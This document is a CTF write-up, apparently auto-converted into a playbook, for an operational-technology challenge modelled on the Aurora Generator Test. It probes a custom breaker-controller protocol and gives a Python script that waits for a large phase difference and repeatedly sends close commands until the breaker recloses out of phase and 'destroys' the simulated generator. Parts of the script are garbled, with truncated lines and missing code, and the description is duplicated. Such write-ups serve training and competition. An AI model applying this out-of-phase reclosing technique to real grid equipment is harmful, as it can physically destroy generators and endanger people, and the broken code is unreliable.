# OT#002 — Substation Breaker

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3471BA498105F357`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: OT002.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/OT002.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

Generator tie breaker at the grid interconnection point. Controller reachable directly over the plant network, small custom binary protocol. Device numbers follow ANSI/IEEE C37.2 convention (52 = AC circuit breaker, 25 = synchronizing check). Command bytes, response formats and any numeric thresholds are not published here: discover them by talking to the endpoint. Sync-check (dev. 25): NOT PRESENT Field incident log, MAR 2007, Idaho National Lab:* the "Aurora Generator Test" — a test generator was remotely reclosed onto the grid while out of phase, producing a sudden torque transient severe enough to physically destroy it, using only an ordinary breaker command. Objective: Physically destroy the generator, then retrieve the flag that records the incident. No source, no binary, no protocol documentation, and no memory-corruption bug: the whole challenge is a process-safety failure.

## Concept

Generator tie breaker at the grid interconnection point. Controller reachable directly over the plant network, small custom binary protocol. Device numbers follow ANSI/IEEE C37.2 convention (52 = AC circuit breaker, 25 = synchronizing check). Command bytes, response formats and any numeric thresholds are not published here: discover them by talking to the endpoint. Sync-check (dev. 25): NOT PRESENT Field incident log, MAR 2007, Idaho National Lab:* the "Aurora Generator Test" — a test generator was remotely reclosed onto the grid while out of phase, producing a sudden torque transient severe enough to physically destroy it, using only an ordinary breaker command. Objective: Physically destroy the generator, then retrieve the flag that records the incident. No source, no binary, no protocol documentation, and no memory-corruption bug: the whole challenge is a process-safety failure.

## Objective

Reproduce the documented solution for OT#002 — Substation Breaker and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Finding the framing
- Telemetry (`op 1`)
- Retrieving the record
- Solution

## Tools

python

## Phases

### analysis: Finding the framing

The endpoint is silent on connect and does not answer arbitrary text. Sending *n* bytes produces exactly floor(n / 5) bytes of 0xff, which reveals that the server consumes fixed 5-byte frames and replies 0xff for every frame it does not understand: Scanning the first byte of a frame ([v, 0, 0, 0, 0]) shows that only five opcodes are valid; everything else returns 0xff: The remaining four bytes are a 32-bit argument; opcodes 2 and 4 ignore it and always answer 00, so the useful surface is 1, 3, a

**Expected:** 5 bytes   -> ff
10 bytes  -> ffff
16 bytes  -> ffffff
40 bytes  -> ffffffff ffffffff

### analysis: Telemetry (`op 1`)

The 11-byte response is: The two floats are phase angles in degrees, not voltages. They advance with wall-clock time since the connection was opened, independently of how many requests are sent: The generator channel turns slightly faster than the grid channel, so the phase difference grows at roughly 7–8°/s and wraps modulo 360: All state is per-connection: reconnecting resets the phases to zero and the breaker to open, so the whole scenario can be replayed on a fresh socket.

**Expected:** [status:1][phase_grid:f32][phase_gen:f32][state:u16]     (little-endian)
...
wait 0.5 s before reading -> f1 ~ 24,  f2 ~ 26
wait 1.0 s                -> f1 ~ 55,  f2 ~ 58
wait 2.0 s                -> f1 ~114,  f2 ~123
wait 3.0 s                -> f1 ~173,  f2 ~189
wait 4.0 s                -> f1 ~233,  f2 ~254
...
t=  0.2s  f1=  0.4  f2=  0.3  diff= -0.1
t=  2.5s  f1=131.9  f2=142.6  diff= 10.7
t=  6.4s  f1=  5.2  f2= 36.1  diff= 30.9
t= 12.0s  f1=348.2  f2= 47.0  diff= 58.9
t= 24.3s  f1=  0.3  f2=119.7  diff=119.4
t= 35.1s  f1=287.1  f2=102.4  diff=175.4

### analysis: Retrieving the record

Once the incident is latched, op5 (open) returns a 129-byte record instead of the usual 01: The first byte is a status byte, followed by the flag string and zero padding.

**Expected:** 00 43 54 46 7b ... 7d 00 00 ... 00
   \_____________ <REDACTED_FLAG>

### exploitation: Solution

1. Connect and wait until |phase_gen - phase_grid| >= 172°, polling op1 (polling does not advance the simulation). 2. Send op3 (close) repeatedly. The first three attempts return 02 (trip); the next one returns 01, closing the breaker out of phase and destroying the generator. 3. Send op5 (open) and parse the 129-byte incident record for the flag.

```python
import re
import select
import socket
import struct
import time

HOST, PORT = "{target_ip}", 6001

def connect():
    return socket.create_connection((HOST, PORT), timeout=5)

def tx(s, frame, quiet=0.25, maxt=2.0):
    """Send one 5-byte frame and collect the full response."""
    s.sendall(frame)
    out, t0, last = b"", time.time(), time.time()
    while time.time() - t0  quiet:
            break
    return out

def read_status(s):
    r = tx(s, bytes([1, 0, 0, 0, 0]))
    assert len(r) == 11, r.hex()
    status = r[0]
    phase_grid, phase_gen = struct.unpack("= 172:
        break
    time.sleep(0.35)

print(f"[*] reclosing at phase difference {diff:.1f} deg")

# 2) Reclose repeatedly: three trips, then the breaker stays closed
#    out of phase and the generator is destroyed.
for i in range(8):
    r = tx(s, bytes([3, 0, 0, 0, 0]))
    status, grid, gen, state = read_status(s)
    print(f"[*] close #{i + 1}: op3={r.hex()} state=<REDACTED_FLAG> "
          f"diff={phase_diff(grid, gen):.1f}")
    if r == b"\x01":
        break
    time.sleep(0.15)

# 3) Read the incident record.
time.sleep(0.3)
r = tx(s, bytes([5, 0, 0, 0, 0]), quiet=0.5, maxt=3.0)
m = re.search(rb"CTF\{[0-9a-fA-F]+\}", r)
print("[+] FLAG:", m.group(0).decode())
s.close()
```

**Expected:** return 02 (trip); the next one returns 01, closing the breaker out of phase and destroying the generator.

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `OT002.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/OT002.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
